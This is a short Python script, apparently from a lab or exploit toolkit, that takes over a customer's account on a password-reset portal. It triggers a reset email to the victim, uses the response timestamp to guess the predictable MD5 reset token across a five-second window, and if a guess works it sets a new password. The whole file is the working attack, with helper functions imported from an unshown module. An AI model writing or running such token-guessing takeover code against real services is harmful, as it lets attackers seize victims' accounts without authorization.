#!/usr/bin/python3 -I
# reset-guess.py <customer> <mode> [<new password>]: ask for the victim's reset, try the five seconds around the answer.
import os, sys; sys.path.insert(0, os.path.dirname(os.path.realpath(__file__)))
from portal_reset import args, ask_reset, md5, opens, take_over
customer, mode, new = args("reset-guess.py <customer> <mode> [<new password>]", 1)
second = ask_reset(customer, mode)                # the victim gets the mail; you get the Date header
for s in range(second - 2, second + 3):
    token = md5("%s:%d" % (customer, s))          # the recipe from your own mail
    if opens(mode, token):
        print("seconds %d: token %s…  → reset page" % (s, token[:8]))
        if new: print("new password %s: %s" % (new, take_over(mode, token, new)))
        sys.exit()
print("no match")
